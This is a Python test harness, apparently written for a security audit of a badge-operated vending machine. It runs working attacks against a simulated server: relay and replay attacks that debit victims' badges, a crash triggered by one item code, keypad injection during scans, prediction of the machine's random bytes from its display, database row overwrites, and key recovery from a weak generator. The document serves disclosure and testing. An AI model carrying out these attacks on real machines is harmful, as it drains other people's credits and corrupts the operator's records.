    Attacker has: a keyless device in the socket, the keypad, and an IR transmitter and receiver that reach
    the victim's badge (which stays in its owner's pocket, asleep). No key at any point.
    Part 1, one debit: read the victim's once (type 1), claim (victim id, that once) in the socket, enter an
    item code, keep the request the machine sends, deliver it to the victim.
    Part 2, chained: the once after a spend is 00:(low byte inverted), so the next requests can be ordered from
    the machine before anything is delivered.
    Part 3, replay: after the first spend the once only alternates between two values, so the two requests of
    part 2 stay valid, in turn, until the victim's badge is next asked for a dump.
    Part 4, without the receiver: a badge that has not been asked for a dump since it was powered up holds once
    0000, so its id alone is enough to order a request it will accept.
    """
    victim = honest_badge(VICTIM, 400)
    start_credits = victim.available()
    bid, once1, seen, spent = ir_read_badge(victim)
    note("read over IR: id %04X, once %04X, %d credits" % (bid, once1, seen - spent))
    device = KeylessDevice(bid, once=once1, seen=768)
    check(not hasattr(device, "key"), "the socket device holds no key")
    with published_server() as s:
        rows0 = len(s.spending_rows())
        print("  part 1: one debit")
        check(s.insert_and_wait(device), "the server accepts a dump claiming the victim's id and current once")
        r = buy(s, "8675309")
        check(len(device.requests) == 1 and r["dispensed"] is None, "code 8675309 (price 50): the machine hands over a request, nothing is vended")
        reply = victim.on_ir(device.requests[0])
        check(len(reply) == 1 and frame.decode(reply[0]).type == frame.T_CONFIRM, "delivered over IR, the victim's badge accepts it and confirms")
        check(victim.spent == 50, "the victim's spent counter rose from 0 to 50")
        check(len(s.spending_rows()) == rows0, "no sale was recorded: the victim paid 50 credits for nothing")

        print("  part 2: chained, using the predictable next once")
        once2 = (~once1) & 0xFF
        check(victim.once == once2, "the victim's once is now %04X = 00:(~%02X), as predicted without asking the badge" % (once2, once1 & 0xFF))
        device.flags |= FLAG_QUEST_DONE          # the quest item's gate is a flag in the dump, so the device sets it
        check(item("47688283")[1] == 75 == max(COSTS[1:33]), "the dearest item below item 33 costs 75 (the quest item; its gate is a dump flag)")
        device.once = once2
        device.after_request = lambda dev, raw: setattr(dev, "once", (~dev.once) & 0xFF)   # claim the one after that next
        s.remove()
        check(s.insert_and_wait(device), "the device claims the predicted once")
        r2 = buy(s, "47688283")
        r3 = buy(s, "47688283")
        check(len(device.requests) == 3 and r2["dispensed"] is None and r3["dispensed"] is None,
              "two more requests (price 75 each) obtained from the machine without touching the victim")
        s.remove()
        frames_before = len(s.ir_log)
        req_a, req_b = device.requests[1], device.requests[2]
        check(bool(victim.on_ir(req_a)) and bool(victim.on_ir(req_b)), "both accepted in order: the victim's spent is now %d" % victim.spent)
        check(victim.spent == 200, "50 + 75 + 75 debited")

        print("  part 3: replay, with no machine")
        check(victim.once == once2, "the once is back at %04X: it only alternates between two values" % once2)
        check(not victim.on_ir(req_b), "control: a request for the other once is ignored")
        twin = copy.deepcopy(victim)
        ir_read_badge(twin)
        check(not twin.on_ir(req_a) and not twin.on_ir(req_b) and twin.spent == victim.spent,
              "control: a copy of the badge that first answers another dump request accepts neither frame")
        n = 0
        while victim.on_ir(req_a if n % 2 == 0 else req_b):
            n += 1
        check(n >= 2, "the same two frames, sent alternately, were accepted %d more times" % n)
        check(victim.available() < 75 and victim.spent == 200 + 75 * n,
              "the victim is drained: %d of %d credits gone, %d left (less than one more request)" % (victim.spent, start_credits, victim.available()))
        check(len(s.ir_log) == frames_before, "the machine saw none of the replayed frames")

        print("  part 4: no receiver, a badge never asked for a dump since power-up")
        other_id = VICTIM + 1
        other = honest_badge(other_id, 200)              # has met 199 badges; was never in the machine, never read
        blind_device = KeylessDevice(other_id, once=0x0000, seen=768)
        check(s.insert_and_wait(blind_device), "the device claims id %04X with once 0000, without having read that badge" % other_id)
        r = buy(s, "8675309")
        check(len(blind_device.requests) == 1 and r["dispensed"] is None, "the machine hands over a request for 50")
        check(bool(other.on_ir(blind_device.requests[0])) and other.spent == 50, "sent to that badge, it is accepted: 50 debited")
    check(not hasattr(device, "key") and not hasattr(blind_device, "key"), "the attacker never held a key: every request was encrypted by the machine")


def C3_keyless_relay():
    """S8. A relay in the socket buys on the account of a real badge that is somewhere else.

    Attacker has: a keyless device in the socket, the keypad, and an IR link from that device to the victim's
    badge. The device forwards frames unchanged in both directions and cannot read the encrypted ones.
    The relay here adds no delay; C9 measures how much delay the server tolerates.
    """
    victim = honest_badge(VICTIM, 120)
    relay = Relay(victim)
    check(not hasattr(relay, "key"), "the relay holds no key")
    with published_server() as s:
        check(s.insert_and_wait(relay), "the server scans what it takes to be badge %04X" % VICTIM)
        check(s.badge_row(VICTIM)[:2] == (120, 120), "and records its real balance, 120 credits")
        r = buy(s, "8675309")
        check(r["outcome"] == "vended" and r["dispensed"] == item("8675309")[2], "a 50-credit item is dispensed at the machine")
        check(victim.spent == 50, "the badge in its owner's pocket was debited 50")
        check(s.spending_rows()[-1] == ("%04X" % VICTIM, 11, 50), "the sale is logged against the victim")
        r = buy(s, "8675309")
        check(r["outcome"] == "vended" and victim.spent == 100, "a second purchase works the same way")
        for d, raw in relay.forwarded[:8]:
            f = frame.decode(raw)
            note("relayed %s: type %d, %d bytes" % (d, f.type, len(raw)))


def C4_server_ended():
    """S10. One dump and one item code end the server process.

    Attacker has: a keyless device in the socket and the keypad. It claims id 0xFFFF, which is no badge's id,
    so it needs no knowledge of which badges have keys.
    """
    device = KeylessDevice(0xFFFF, seen=768)
    with published_server() as s:
        check(s.insert_and_wait(device), "the server accepts a dump claiming id FFFF")
        check(s.badge_row(0xFFFF) is not None, "and stores a database row for it")
        r = s.buy("5663")
        time.sleep(0.5)
        check(not s.alive(), "after code 5663 the server process has exited")
        m = re.search(r"(Can't use [^\n]* as an ARRAY ref[^\n]*?) at \S+ (line \d+)", s.log)
        check(m is not None, "perl died: %s, %s" % (m.groups() if m else (s.log[-200:], "")))
        check(r["dispensed"] is None and not device.requests, "nothing was dispensed and no request was sent")
    missing = [i for i in range(0x300) if i not in MACHINE_KEYS]
    note("for scale (from the key file, not attacker knowledge): %d of 768 badge ids have no key either" % len(missing))


class _PressOn:
    """Test fixture, not attacker equipment: an honest badge plus a finger that presses keys at the moment the
    machine sends its nth frame of a given type."""

    def __init__(self, badge, sim, keys, ftype=frame.T_DUMP_REQ, nth=1):
        self.badge, self.sim, self.keys, self.ftype, self.nth = badge, sim, keys, ftype, nth
        self.count = 0

    def on_ir(self, raw):
        if raw[7] == self.ftype:
            self.count += 1
            if self.keys and self.count == self.nth:
                self.sim.press(self.keys)
                self.keys = None
        return self.badge.on_ir(raw)


def C5_keys_during_scan():
    """S16. Keys pressed while the machine is busy with a badge are acted on afterwards, against that badge.

    Attacker has: the keypad only. The victim is whoever puts an honest badge in the socket.
    The server empties its keypad buffer after a scan (line 668) "to prevent accidental vends", but keys
    pressed meanwhile are still inside the controller board and are fetched on the next pass. The server
    fetches keys once per pass of its main loop and handles a purchase inside one pass. So the window is not
    only the insertion scan: it runs from the moment the server fetches one keypad entry (the owner's own
    purchase) to the end of the scan that follows it.
    Part 1: keys pressed during the insertion scan. Part 2: keys pressed during the owner's own purchase.
    """
    code = "75"
    num, price, slot = item(code)
    with published_server() as s:
        victim = honest_badge(VICTIM, 120, awake=True)
        print("  part 1: during the insertion scan")
        s.insert(_PressOn(victim, s, code + "Z"))
        end = time.time() + 15
        while time.time() < end and not s.ctrl.dispensed:
            time.sleep(0.05)
        settle(s)
        check(s.ctrl.dispensed == [slot], "the attacker's choice (item %d, slot %s) was dispensed as soon as the scan ended" % (num, slot))
        check(victim.spent == price, "the victim's badge paid %d credits; its owner pressed nothing" % price)
        check(s.spending_rows()[-1] == ("%04X" % VICTIM, num, price), "the sale is logged against the victim")
    for label, ftype, nth in (("the machine's spend request", frame.T_SPEND, 1), ("its verify rescan", frame.T_DUMP_REQ, 2)):
        with published_server() as s:
            print("  part 2: during the owner's own purchase, at %s" % label)
            victim = honest_badge(VICTIM, 120, awake=True)
            rows0 = len(s.spending_rows())
            check(s.insert_and_wait(_PressOn(victim, s, code + "Z", ftype, nth)), "an honest badge is scanned")
            r = buy(s, "42")
            check(r["outcome"] == "vended" and r["dispensed"] == item("42")[2], "its owner buys code 42 (price 25) and gets it")
            end = time.time() + 15
            while time.time() < end and len(s.ctrl.dispensed) < 2:
                time.sleep(0.05)
            settle(s)
            check(s.ctrl.dispensed == [item("42")[2], slot], "then the attacker's item %d is dispensed too, with no further keypress" % num)
            check(victim.spent == 25 + price, "the badge paid %d + %d" % (25, price))
            check(s.spending_rows()[rows0:] == [("%04X" % VICTIM, item("42")[0], 25), ("%04X" % VICTIM, num, price)],
                  "both sales are logged against the victim")
    with published_server() as s:
        print("  control: the same digits typed before the badge goes in")
        victim = honest_badge(VICTIM, 120, awake=True)
        s.press(code)
        end = time.time() + 5
        while time.time() < end and s.ctrl.keys:
            time.sleep(0.02)
        check(s.insert_and_wait(victim), "badge scanned")
        r = buy(s, "")
        check(r["outcome"] == "invalid" and not s.ctrl.dispensed and victim.spent == 0,
              "enter alone is an invalid entry: digits fetched before the scan were discarded, as the server intends")


# ---- C6: the display ----------------------------------------------------------------------------
class DisplayWatcher:
    """What a person standing at the machine sees: each 4-character window the server writes to the 7-segment
    display, in order. Also notes when the controller hands keys to the server (the watcher pressed them)."""

    def __init__(self, sim):
        self.sim = sim
        self.windows = []              # 4 bytes of segments each, decimal points masked off
        self.fetch_marks = []          # len(self.windows) at each keypad fetch
        inner = sim.ctrl._command

        def tap(cmd, p):
            if cmd == 0x04 and sim.ctrl.keys:
                self.fetch_marks.append(len(self.windows))
            if cmd == 0x01 and len(p) == 5:
                self.windows.append(bytes(b & 0x7F for b in p[:4]))
            return inner(cmd, p)
        sim.ctrl._command = tap

    @staticmethod
    def _expected(text):
        """The windows the server shows for a display string, as update_display() scrolls it."""
        shown = "    " + text
        seq = []
        for k in range(len(shown) + 2):
            w = bytes(FONT.get(c, 0) for c in shown[k:k + 4].ljust(4))
            if not seq or seq[-1] != w:
                seq.append(w)          # an unchanged window is not sent again
        return seq

    def press_and_read(self, keys, candidates, timeout=8.0):
        """Press keys, then read the display until exactly one of `candidates` fits what scrolled past.
        Returns its index."""
        n_marks = len(self.fetch_marks)
        self.sim.press(keys)
        end = time.time() + timeout
        blank = bytes(4)
        exp = [self._expected(c) for c in candidates]
        while time.time() < end:
            time.sleep(0.02)
            with self.sim.lock:
                if len(self.fetch_marks) <= n_marks:
                    continue
                seen = self.windows[self.fetch_marks[n_marks]:]
            while seen and seen[0] == blank:
                seen = seen[1:]
            if not seen:
                continue
            fits = [i for i, e in enumerate(exp) if e[1:1 + len(seen)] == seen]
            if len(fits) == 1:
                return fits[0]
            if not fits:
                raise Fail("the display shows none of the expected messages")
        raise Fail("could not read the display message in time")


class PerlRand:
    """Perl's rand() from a known 48-bit state."""

    def __init__(self, state):
        self.x = state

    def draw(self, n):
        self.x = (self.x * RAND_A + RAND_C) & MASK48
        return (self.x * n) >> 48


def recover_rand_state(observations):
    """All generator states consistent with [(draw index, n, int(rand(n)) value), ...]. Runs the C helper
    harness/drand48_state.c (built on first use into build/)."""
    src = os.path.join(HERE, "drand48_state.c")
    exe = os.path.join(ROOT, "build", "drand48_state")
    if not os.path.exists(exe) or os.path.getmtime(exe) < os.path.getmtime(src):
        os.makedirs(os.path.dirname(exe), exist_ok=True)
        subprocess.run(["cc", "-O3", "-pthread", "-o", exe, src], check=True)
    p = subprocess.run([exe] + ["%d:%d:%d" % o for o in observations], capture_output=True, text=True)
    if p.returncode != 0:
        raise Fail("drand48_state failed: " + p.stderr.strip())
    return [int(line.split()[1]) for line in p.stdout.splitlines() if line.startswith("STATE")]


def C6_predict_vendo_once(n_solve=20, n_sync=6, away=15):
    """S17. The machine's three random request bytes are predicted from its display before they are drawn.

    Attacker has: sight of the 7-segment display, the keypad, and any object the server will scan (here a
    keyless device). No key, no knowledge of the server's seed or of how long it has been running.
    The server never seeds rand(); one stream picks every display message and the three "vendo once" bytes.
    Each "invalid selection" message is int(rand(10)); enter alone produces one.
    """
    messages = STRINGS["invalid_selection_strings"]
    with published_server() as s:
        watcher = DisplayWatcher(s)
        t0 = time.time()
        seen = [watcher.press_and_read("Z", messages) for _ in range(n_solve)]
        note("%d messages read off the display in %.0f s: %s" % (n_solve, time.time() - t0, " ".join(map(str, seen))))
        t0 = time.time()
        states = recover_rand_state([(i, len(messages), v) for i, v in enumerate(seen)])
        check(len(states) == 1, "exactly one 48-bit generator state fits them (found in %.1f s)" % (time.time() - t0))
        rng = PerlRand(states[0])
        for v in seen[1:]:
            assert rng.draw(len(messages)) == v
        # The attacker steps away; the idle display keeps drawing from the same stream (two draws per idle message).
        # Back at the machine it reads a few more messages and finds its place in the stream.
        time.sleep(away)
        again = [watcher.press_and_read("Z", messages) for _ in range(n_sync)]
        skipped = None
        for k in range(2000):
            probe = PerlRand(rng.x)
            if [probe.draw(len(messages)) for _ in range(n_sync)] == again:
                skipped, rng = k, probe
                break
            rng.draw(2)
        check(skipped is not None, "after %d s away: resynchronised on %d further messages; %d unseen draws had been made meanwhile"
              % (away, n_sync, skipped or 0))

        ahead = PerlRand(rng.x)
        predicted_msgs = [ahead.draw(len(messages)) for _ in range(3)]
        note("prediction, before pressing: the next three messages will be %s" % ", ".join(repr(messages[i]) for i in predicted_msgs))
        shown = [watcher.press_and_read("Z", messages) for _ in range(3)]
        check(shown == predicted_msgs, "the display then showed exactly those three")
        rng = ahead

        # a purchase attempt: the scan draws rand(4) (scan message) and rand(9) (balance message), then the three bytes
        ahead = PerlRand(rng.x)
        ahead.draw(4), ahead.draw(9)
        predicted = bytes(ahead.draw(255) for _ in range(3))
        note("prediction, before the purchase: the request will carry vendo once %s" % predicted.hex())
        device = KeylessDevice(ME, once=0xBEEF, seen=768)
        check(s.insert_and_wait(device), "a keyless device is scanned")
        s.buy("5663")
        check(len(device.requests) == 1, "the machine sent its spend request")
        plain = speck.decrypt(MACHINE_KEYS[ME], device.requests[0][10:20])
        check(sum(plain) & 0xFF == 0, "final check: the test decrypts the request with the key-file entry (the attacker cannot)")
        check(bytes(plain[6:9]) == predicted, "final check: the three random bytes in it are %s, as predicted" % bytes(plain[6:9]).hex())
        check(bytes(plain[:6]) == bytes([ME >> 8, ME & 0xFF, 0xBE, 0xEF, 0x00, 0x01]),
              "so the attacker knew all ten plaintext bytes of the request before it was encrypted")


def C7_database_rows():
    """S18. Database rows are created or overwritten for any id.

    Attacker has: a keyless device in the socket and the keypad. Nothing is bought; no key is involved.
    The id whose row is overwritten is 0282, the one named in the clear in the frame captured at the event (A2).
    The database is read by the test only, to show each row before and after.
    """
    with published_server() as s:
        target = "%04X" % EVENT_ID
        old = db_rows(s, "select credits, interaction_cnt, spent from badge_data where id = ?", (target,))[0]
        note("row %s as recorded at the event: credits %s, seen %s, spent %s" % ((target,) + tuple(old)))
        device = KeylessDevice(int(target, 16), seen=0, spent=0xFFFF)
        check(s.insert_and_wait(device), "dump claiming id %s with nothing seen and spent FFFF is accepted" % target)
        new = db_rows(s, "select credits, interaction_cnt, spent from badge_data where id = ?", (target,))[0]
        check(new == (-65535, 0, "FFFF"), "that badge's row now reads credits -65535, seen 0, spent FFFF")
        s.remove()

        check(not db_rows(s, "select 1 from badge_data where id = 'BEEF'"), "id BEEF is not in the database")
        device = KeylessDevice(0xBEEF, seen=768, flags=FLAG_CON_START | FLAG_EGG, egg_from=0x0223)
        eggs0 = db_rows(s, "select count from eggs where id = '0223'")[0][0]
        check(s.insert_and_wait(device), "dump claiming id BEEF, 768 seen, and an egg from speaker 0223 is accepted")
        check(db_rows(s, "select credits, interaction_cnt from badge_data where id = 'BEEF'") == [(768, 768)],
              "a row for BEEF now exists with 768 credits")
        s.remove()
        check(s.insert_and_wait(device), "scanned a second time")
        eggs = db_rows(s, "select count from eggs where id = '0223'")[0][0]
        check(eggs == eggs0 + 2, "speaker 0223's egg count went from %d to %d: one per scan" % (eggs0, eggs))
        s.press("A310D8D410Z")
        end = time.time() + 10
        while time.time() < end and db_rows(s, "select flamingo_code from badge_data where id = 'BEEF'") != [(1,)]:
            time.sleep(0.05)
        check(db_rows(s, "select flamingo_code from badge_data where id = 'BEEF'") == [(1,)] and not s.ctrl.dispensed,
              "the keypad code A310D8D410 set the 'flamingo' mark on that row")
        check(not device.requests and s.alive(), "no spend request was ever sent: none of this touches the cipher")


class _Silent:
    def __init__(self):
        self.asked = 0

    def on_ir(self, raw):
        self.asked += raw[7] == frame.T_DUMP_REQ
        return []


def C8_silent_object_stalls():
    """S20. Anything in the socket that does not answer stalls the machine for about 40 seconds.

    Attacker has: any object that closes the socket's presence contact. While the server retries the scan it
    reads no keys and serves nobody.
    """
    obj = _Silent()
    with published_server() as s:
        m0, t0 = s.mark(), time.time()
        s.insert(obj)
        time.sleep(1.0)
        s.press("Z")                               # somebody tries the keypad during the stall
        m = s.wait_log(r"Dump failed", timeout=70, since=m0)
        dt = time.time() - t0
        check(m is not None and 35 <= dt <= 50, "the server gave up on the scan after %.0f s" % dt)
        check(obj.asked == 10, "it had sent 10 dump requests, each followed by a wait of up to 3 s and a 1 s pause")
        check("invalid entry" not in s.log_since(m0)[:m.start() - m0], "a key pressed during the stall was not looked at until it was over")
        check(s.alive(), "the server is still running afterwards; pulling the object and putting it back repeats the stall")


class _Lagged:
    """Test fixture: a slow path between the machine and whatever answers it. Each answer reaches the machine's
    IR receiver `lag` seconds after the machine's frame went out (`lag_reply` for the answer to a spend request,
    if given). Stands for the round trip of a relay link. Notes when each spend request went out."""

    def __init__(self, sim, inner, lag=0.0, lag_reply=None):
        self.sim, self.inner, self.lag = sim, inner, lag
        self.lag_reply = lag if lag_reply is None else lag_reply
        self.request_times = []

    def on_ir(self, raw):
        if raw[7] == frame.T_SPEND:
            self.request_times.append(time.time())
        out = [bytes(r) for r in (self.inner.on_ir(raw) or [])]
        delay = self.lag_reply if raw[7] == frame.T_SPEND else self.lag
        if not delay or not out:
            return out

        def arrive():
            with self.sim.lock:
                for r in out:
                    self.sim.ir_log.append(("b>v", r))
                    self.sim.ctrl.ir_receive(r)
        t = threading.Timer(delay, arrive)
        t.daemon = True
        t.start()
        return []


def C9_relay_time_budget(reply_lag=2.5):
    """S8, timing. How slow the relay of C3 may be: the server's wait for the reply ends between 2 and 3 seconds
    after the request, and a reply that comes later costs the far badge its credits with nothing vended.

    Attacker has: as C3, with a slow link. The server times the wait with time(), which counts whole seconds
    (lines 475-478: loop while time() - start < 3). A request sent f seconds into a second is therefore given
    3 - f seconds. The scan has no such limit in practice: a dump that misses one of its 10 tries is taken as
    the answer to the next.
    Part 1: 1.5 s round trip on every frame. Part 2: the reply 2.5 s late, at two phases of the clock.
    Part 3: the dump 3.5 s late.
    """
    print("  part 1: every answer arrives 1.5 s late")
    victim = honest_badge(VICTIM, 120)
    with published_server() as s:
        link = _Lagged(s, Relay(victim), lag=1.5)
        check(s.insert_and_wait(link, timeout=40), "the server scans the far badge through the slow relay")
        r = buy(s, "8675309", timeout=40)
        check(r["outcome"] == "vended" and r["dispensed"] == item("8675309")[2] and victim.spent == 50,
              "a 50-credit item is dispensed and the far badge is debited 50")

    print("  part 2: the reply to the spend request arrives %.1f s late (dumps on time)" % reply_lag)
    seen = {}
    for attempt, phase in enumerate((0.05, 0.62, 0.05, 0.62, 0.05, 0.62)):
        victim = honest_badge(VICTIM, 120)
        with published_server() as s:
            link = _Lagged(s, Relay(victim), lag_reply=reply_lag)
            if not s.insert_and_wait(link):
                raise Fail("relay was not scanned")
            settle(s)
            rows0 = len(s.spending_rows())
            time.sleep((phase - time.time()) % 1.0)       # press enter at a chosen point of the wall-clock second
            r = buy(s, "5663", timeout=15)
            if len(link.request_times) != 1:
                raise Fail("expected exactly one spend request")
            f = link.request_times[0] % 1.0
            allowed = 3.0 - f
            if abs(allowed - reply_lag) < 0.15:
                note("request sent %.2f s into a second: too close to the limit to call, trial not counted" % f)
                continue
            vended = r["outcome"] == "vended"
            check(vended == (reply_lag < allowed) and victim.spent == 1,
                  "request sent %.2f s into a second, so the server waits %.2f s: %s; the far badge was debited"
                  % (f, allowed, "reply in time, item dispensed" if vended else "reply too late, crypto error, nothing dispensed"))
            if not vended:
                check(r["dispensed"] is None and len(s.spending_rows()) == rows0 and s.alive(),
                      "no sale is recorded for it and the server keeps running")
            seen[vended] = True
        if len(seen) == 2:
            break
    check(len(seen) == 2, "the same %.1f s delay was accepted at one phase of the clock and refused at another" % reply_lag)

    print("  part 3: every dump arrives 3.5 s late")
    inner = KeylessDevice(ORACLE_ID, once=0xC0DE)
    with published_server() as s:
        t0 = time.time()
        scanned = s.insert_and_wait(_Lagged(s, inner, lag=3.5), timeout=40)
        check(scanned and inner.dumps_sent >= 2, "the device is scanned all the same, %.1f s after insertion; the server had asked %d times by then"
              % (time.time() - t0, inner.dumps_sent))


def _scratch_key_file(changes):
    """A copy of the machine's key file with the entries in `changes` appended (the last entry for an id wins,
    server lines 204-212). Returns (directory to delete afterwards, path)."""
    d = tempfile.mkdtemp(prefix="evil_keys_")
    path = os.path.join(d, "keys.txt")
    with open(path, "w") as f:
        f.write(open(KEY_FILE).read().rstrip("\n") + "\n")
        for badge_id, key in changes.items():
            f.write("%d,%s\n" % (badge_id, bytes(key).hex()))
    return d, path


def _oracle_frame(keys_path, badge_id, once, code="5663"):
    """Steps 1-3 of C1 against a server started with the given key file: the one spend request."""
    device = KeylessDevice(badge_id, once=once, seen=768)
    with published_server(keys_path) as s:
        if not s.insert_and_wait(device):
            raise Fail("device was not scanned")
        buy(s, code)
    if len(device.requests) != 1:
        raise Fail("expected one spend request, got %d" % len(device.requests))
    return device.requests[0]


def C10_key_search_follows_the_key_file():
    """S5, limits. The key search of C1 finds whatever weak-generator key the machine holds, and misses one
    that lies beyond the session positions it was told to try.

    Attacker has: as C1. Server variant: none; the published server is started with a key file in which the
    entry for id 0030 is replaced (a) by the key at position 5 of generator seed 123456789, (b) by the key at
    position 150 of seed 1000000. The scanners try positions 0..103 by default; that bound is taken from the
    2022 key file, whose largest position is 99.
    """
    from proto.drand48 import key_stream
    _, price, slot = item("5663")
    print("  (a) another seed, position 5")
    key_a = dict(key_stream(123456789, 6))[5]
    d, path = _scratch_key_file({ORACLE_ID: key_a})
    try:
        request = _oracle_frame(path, ORACLE_ID, 0xC0DE)
        key, seed, pos, dt, tool = recover_key(ORACLE_ID, 0xC0DE, request, price=price, blind=True)
        check(key is not None and (seed, pos) == (123456789, 5), "%s, whole seed space, no hint: seed %s, position %s in %.1f s" % (tool, seed, pos, dt))
        check(key != MACHINE_KEYS[ORACLE_ID], "final check: the key found is not the one in the published key file")
        with published_server(path) as s:
            device = Spender(ORACLE_ID, key, cnt=768, spent=0)
            check(s.insert_and_wait(device), "the device claims id %04X with the key found" % ORACLE_ID)
            got = sum(buy(s, "8675309")["outcome"] == "vended" for _ in range(3))
            check(got == 3, "3 of 3 purchases dispensed by the server that holds that key")
        check(key == key_a, "final check: it is the key that was installed")
    finally:
        shutil.rmtree(d, ignore_errors=True)

    print("  (b) position 150 (seeds 0..2000000 searched: NOT blind in the seed)")
    key_b = dict(key_stream(1000000, 151))[150]
    d, path = _scratch_key_file({ORACLE_ID: key_b})
    try:
        request = _oracle_frame(path, ORACLE_ID, 0xC0DE)
        key, seed, pos, dt, tool = recover_key(ORACLE_ID, 0xC0DE, request, price=price, window=(0, 2000000))
        check(key is None, "with the default 104 positions %s finds nothing, although the seed is inside the range searched" % tool)
        key, seed, pos, dt, tool = recover_key(ORACLE_ID, 0xC0DE, request, price=price, window=(0, 2000000), keys_per_seed=160)
        check(key == key_b and (seed, pos) == (1000000, 150), "told to try 160 positions it finds the key: seed %s, position %s" % (seed, pos))
    finally:
        shutil.rmtree(d, ignore_errors=True)


def C11_key_not_from_generator():
    """LONG. S5, control. With a key that did not come from the weak generator, the chain of C1 stops at the
    search: the whole space is tried and nothing is found. This also times the whole space.

    Attacker has: as C1. Server variant: none; the published server is started with a key file in which the
    entry for id 0030 is replaced by 9f3ac1e45b7702d6884e, ten bytes that are not generator output.
    """
    sys.path.insert(0, os.path.join(ROOT, "cracker"))
    import keyseed
    key_c = bytes.fromhex("9f3ac1e45b7702d6884e")
    check(keyseed.locate(key_c) is None, "keyseed.py: those ten bytes are not consecutive outputs of the generator")
    d, path = _scratch_key_file({ORACLE_ID: key_c})
    try:
        request = _oracle_frame(path, ORACLE_ID, 0xC0DE)
        note("the one frame the attacker holds: %s" % request.hex())
        key, seed, pos, dt, tool = recover_key(ORACLE_ID, 0xC0DE, request, price=item("5663")[1], blind=True)
        check(key is None, "%s tried all 2^32 seeds x 104 positions in %.1f s and returned no key" % (tool, dt))
        p = speck.decrypt(key_c, request[10:20])
        check(bytes(p[:6]) == bytes([ORACLE_ID >> 8, ORACLE_ID & 0xFF, 0xC0, 0xDE, 0x00, 0x01]) and sum(p) & 0xFF == 0,
              "final check: the frame was a normal request under the installed key; only the key's origin differs from C1")
    finally:
        shutil.rmtree(d, ignore_errors=True)
    return {"tool": tool, "seconds": dt}


# ---------------------------------------------------------------------------------------------
# D: a device in the socket and the keypad, with one recovered key
def link_summary(log):
    """All that the server learns about what is in the socket: for each frame on the IR link,
    (direction, type, sender id, credits shown if it is a dump)."""
    out = []
    for d, raw in log:
        f = frame.decode(raw)
        shown = None
        if f.type == frame.T_DUMP:
            dump = Dump.decode(f.data)
            shown = dump.interaction_cnt - dump.spent
        out.append((d, f.type, f.badge_id, shown))
    return out


def D1_sale_logged_against_other_id():
    """S13 (and state-campaign result c3 for a device). A sale is logged against an id that did not pay and
    whose key the attacker does not have.

    Attacker has: a socket device with ONE key (id 01B5, recovered as in A1) and the keypad.
    The server's verify rescan (line 571) is not tied to the id it charged.
    Part 1: the device claims the other id from the verify rescan on.
    Part 2: it changes its claim earlier, between the digits and the enter key. The server asks for no dump
    in between, so it cannot tell the two apart: the frames on the IR link are the same. This is what the state
    campaign's "stale record" c3 comes to when the thing in the socket is one device.
    """
    key = one_recovered_key()
    print("  part 1: the claim changes after the reply")
    device = EmulatedBadge(ME, key, cnt=100, spent=0)
    device.after_reply = lambda dev: setattr(dev, "id", VICTIM)       # from the verify rescan on, claim another id
    with published_server() as s:
        rows0 = len(s.spending_rows())
        check(s.insert_and_wait(device), "device scanned as id %04X with 100 credits" % ME)
        r = buy(s, "42")
        check(r["outcome"] == "vended" and r["dispensed"] == item("42")[2], "a 25-credit item is dispensed")
        check(len(device.requests) == 1 and device.requests[0][:2] == bytes([ME >> 8, ME & 0xFF]),
              "the one request was encrypted for id %04X: the handshake used the attacker's own key" % ME)
        check(s.spending_rows()[rows0:] == [("%04X" % VICTIM, 3, 25)], "the only new spending row names id %04X" % VICTIM)
        check(s.badge_row(ME)[0] == 100, "the record of id %04X still shows 100 credits: nothing says it paid" % ME)
        check(s.badge_row(VICTIM)[0] == 75, "the record of id %04X now shows the attacker's numbers (75 credits)" % VICTIM)
        link1 = link_summary(s.ir_log)[:6]

    print("  part 2: the claim changes before the enter key")
    device = OneKeyDevice(ME, key, seen=100)
    with published_server() as s:
        rows0 = len(s.spending_rows())
        check(s.insert_and_wait(device), "device scanned as id %04X with 100 credits" % ME)
        s.press("42")
        end = time.time() + 5
        while time.time() < end and s.ctrl.keys:
            time.sleep(0.02)
        time.sleep(0.3)

        def pay(dev, amount):
            dev.seen, dev.spent = 100, amount            # the scanned record with the price added to spent
        device.after_answer = pay
        device.claim_id, device.seen = VICTIM, 0         # from now on "another badge" with no credits
        s.press("Z")
        end = time.time() + 15
        while time.time() < end and not s.ctrl.dispensed:
            time.sleep(0.05)
        settle(s)
        check(s.ctrl.dispensed == [item("42")[2]], "the 25-credit item is dispensed")
        check(s.spending_rows()[rows0:] == [("%04X" % VICTIM, 3, 25)], "the sale is logged against id %04X" % VICTIM)
        link2 = link_summary(s.ir_log)[:6]
    for a in link1:
        note("on the link, both parts: %s type %d, sender %04X%s" % ("machine>socket" if a[0] == "v>b" else "socket>machine", a[1], a[2],
                                                                    "" if a[3] is None else ", %d credits shown" % a[3]))
    check(link1 == link2 and [x[1] for x in link1] == [1, 2, 3, 4, 1, 2], "the six frames of the purchase are the same in part 1 and part 2")

    with published_server() as s:
        print("  control: the same device scanned as the second id from the start")
        device = OneKeyDevice(ME, key, seen=100)
        device.claim_id = VICTIM
        s.insert_and_wait(device)
        r = buy(s, "42")
        check(r["dispensed"] is None and not device.requests and r["outcome"] == "crypto_error",
              "no sale: the request is encrypted for id %04X and the device cannot read it" % VICTIM)


def D2_stale_record_two_objects():
    """State-campaign result c3 as two objects. The thing in the socket is exchanged between two status polls:
    the server does not scan again and sends the spend request for the first object's record to the second.
    A second object that cannot answer for the first id gets nothing, and is not debited.

    Attacker has: a socket device with ONE key (id 01B5) and the keypad. The second object is somebody else's
    honest badge (firmware model). The exchange is made inside the harness lock, which stands for "between two
    status polls"; by hand it would have to be that fast.
    """
    key = one_recovered_key()
    device = OneKeyDevice(ME, key, seen=100)
    victim = honest_badge(VICTIM, 120, awake=True)
    with published_server() as s:
        rows0 = len(s.spending_rows())
        check(s.insert_and_wait(device), "the attacker's device is scanned as id %04X with 100 credits" % ME)
        scanned_once = device.dump_log[-1][1]
        s.press("42")
        end = time.time() + 5
        while time.time() < end and s.ctrl.keys:
            time.sleep(0.02)
        time.sleep(0.3)
        n0, m0 = len(s.ir_log), s.mark()
        with s.lock:                                      # between two status polls: the presence line never reads low
            s.socketed = victim
            s.press("Z")
        check(s.wait_log(r"Warning cyrpto error detected", timeout=15, since=m0) is not None, "after enter the server reports a crypto error")
        settle(s)
        after = [(d, frame.decode(raw)) for d, raw in s.ir_log[n0:]]
        check(after and after[0][1].type == frame.T_SPEND, "the first frame it sent after the exchange was a spend request, not a dump request")
        p = speck.decrypt(key, after[0][1].data)
        check(((p[0] << 8) | p[1], (p[2] << 8) | p[3], (p[4] << 8) | p[5]) == (ME, scanned_once, 25),
